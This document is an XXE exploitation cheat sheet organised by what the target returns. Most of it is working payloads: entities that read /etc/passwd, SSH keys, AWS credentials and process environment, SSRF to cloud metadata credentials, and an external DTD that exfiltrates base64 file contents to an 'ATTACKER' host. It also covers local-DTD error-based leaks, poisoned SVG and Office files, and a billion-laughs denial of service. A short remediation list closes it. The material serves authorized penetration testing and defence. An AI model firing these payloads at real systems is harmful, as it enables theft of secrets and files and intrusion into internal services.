---
title: XML external entities — Reference
brand: X<span>XE</span>
tagline: XXE reference · by what comes back
sub: An entity is a name for a value. A value can be a file, or an address
---
A practical reference for finding and exploiting **XML external entity injection**. It is organised
by what the application shows you: the value itself, an error, or nothing at all. Use only on
systems you are authorized to test. `ATTACKER` is a server you control.

# Workflow

```
1. Find where XML goes in: bodies with Content-Type xml, SOAP, RSS, SAML, sitemaps, and the files
   that are XML underneath (SVG, DOCX, XLSX, PPTX, ODT, GPX, plist).
2. Does a value you send come back in the answer?       -> in-band
3. Declare an entity with a value of your own and use it. Expanded? The parser honours DOCTYPEs.
4. Make it external: file:///etc/passwd, then your own server.
5. Nothing comes back? Check for errors that quote your input, then for requests to your server.
```

```
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY probe "expanded-7x">]>
<r><field>&probe;</field></r>
```

# The value comes back

## In-band: read a file {#in-band}

```
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<invoice><customer>&x;</customer></invoice>
```

Put `&x;` in every field in turn: only some are echoed. Files worth asking for:

```
/etc/passwd   /etc/hostname   /etc/hosts   /proc/self/environ   /proc/self/cmdline
the application's own configuration (database passwords, API keys)   ~/.ssh/id_rsa   ~/.aws/credentials
```

## From XXE to SSRF {#ssrf}

The address of an entity can be a URL. The server fetches it and pastes the answer in.

```
<!DOCTYPE r [<!ENTITY x SYSTEM "http://127.0.0.1:8080/admin">]>
<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
```

## Files that are not XML {#files-that-are-not-xml}

What an entity brings in is parsed as XML. Source code, HTML, binary files and anything with a
stray `<` or `&` break the document.

```
# PHP: read the file through a filter that leaves only letters and digits
<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
<!ENTITY x SYSTEM "php://filter/read=string.rot13/resource=index.php">

# Anywhere: wrap the file in CDATA with parameter entities, in a DTD you host
<!ENTITY % start "<![CDATA[">
<!ENTITY % file SYSTEM "file:///etc/fstab">
<!ENTITY % end "]]>">
<!ENTITY % all "<!ENTITY joined '%start;%file;%end;'>">
%all;
# ...then in the document:  <!DOCTYPE r SYSTEM "http://ATTACKER/wrap.dtd"> <r>&joined;</r>

# Java: a directory listing            <!ENTITY x SYSTEM "file:///etc/">
# Java: files inside archives          jar:file:///tmp/a.zip!/inner.txt
```

# No DOCTYPE allowed

## XInclude {#xinclude}

When your input is only a fragment inside a document the server builds, you cannot declare
entities. If the server processes XInclude, an element does the same job:

```
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

`parse="text"` matters: without it the file would have to be XML.

## A parser you were not told about {#content-type}

Many JSON endpoints still accept XML. Change the header and translate the body.

```
POST /api/quote                         POST /api/quote
Content-Type: application/json          Content-Type: application/xml

{"client": "x", "pages": 10}            <?xml version="1.0"?>
                                        <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
                                        <quote><client>&x;</client><pages>10</pages></quote>
```

Also try `text/xml`, and a form field sent as `application/x-www-form-urlencoded` whose value is
XML.

## Files with XML inside {#files-with-xml-inside}

```
# SVG: an image that is an XML document
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="60">
  <title>&x;</title>
  <text x="10" y="30">&x;</text>
</svg>

# Office documents: a ZIP of XML files
unzip book.xlsx -d book && cd book
#   xlsx: xl/sharedStrings.xml (cell text), xl/workbook.xml      docx: word/document.xml
#   any:  [Content_Types].xml, docProps/core.xml
#   add the DOCTYPE and use the entity in a value that the application shows
zip -r ../evil.xlsx .
```

# Nothing comes back

## Blind, out-of-band {#blind-out-of-band}

First prove the parser fetches things for you:

```
<!DOCTYPE r [<!ENTITY % ping SYSTEM "http://ATTACKER/ping"> %ping;]>
<r/>
```

Then make it carry a file. The value of one entity has to end up inside the address of another,
and that is only allowed in an **external DTD**. Host this as `evil.dtd`:

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/hostname">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://ATTACKER/x?d=%file;'>">
%wrap;
%send;
```

and send a document that loads it:

```
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://ATTACKER/evil.dtd"> %ext;]>
<r/>
```

> `&#x25;` is a percent sign: the inner declaration must not be read as an entity reference until
> the outer one is expanded. Without a base64 filter, only files with a single line and no odd
> characters fit in a URL. FTP (`ftp://ATTACKER/%file;`) carries multi-line files on older Java.

## Blind, error-based {#blind-error-based}

If parser errors are shown, a file can travel in an error message. Ask for a file that does not
exist, with the secret as its name.

```
# With a DTD you host:
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % wrap "<!ENTITY &#x25; fail SYSTEM 'file:///nowhere/%file;'>">
%wrap;
%fail;
# -> failed to load external entity "file:///nowhere/web-01"
```

No way out to your server? Use a DTD that is **already on the target's disk**. If it defines a
parameter entity and then uses it at the top level, declare that entity yourself first: the first
declaration wins, and your text is read as part of that file, where nesting is allowed.

```
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % local SYSTEM "file:///usr/share/app/schema.dtd">
  <!ENTITY % the_one_it_uses '
    <!ENTITY &#x25; file SYSTEM "file:///etc/hostname">
    <!ENTITY &#x25; wrap "<!ENTITY &#x26;#x25; fail SYSTEM &#x27;file:///nowhere/&#x25;file;&#x27;>">
    &#x25;wrap;
    &#x25;fail;
  '>
  %local;
]>
<r/>
```

DTDs that are often there:

```
/usr/share/yelp/dtd/docbookx.dtd              entity ISOamso          (GNOME desktops)
/usr/share/xml/fontconfig/fonts.dtd           entity constant
/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd        entity url.attribute.set
C:\Windows\System32\wbem\xml\cim20.dtd        entity SuperClass
```

# Denial of service

Worth knowing, not worth firing at a production system.

```
<!DOCTYPE r [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>
<r>&c;</r>            (billion laughs: each level multiplies by ten)
```

# Remediation

- Turn off DTDs altogether if you can. Otherwise turn off external entities and external DTD
  loading in the parser, and do not expand entities into the document.
- PHP: do not pass `LIBXML_NOENT` or `LIBXML_DTDLOAD`. Java: `disallow-doctype-decl`. .NET:
  `DtdProcessing.Prohibit`. Python: `defusedxml`.
- Do not call XInclude on documents that contain user input.
- Treat SVG and Office uploads as XML from an untrusted source.
- Accept one content type per endpoint and reject the rest.
- Do not show parser errors to users.
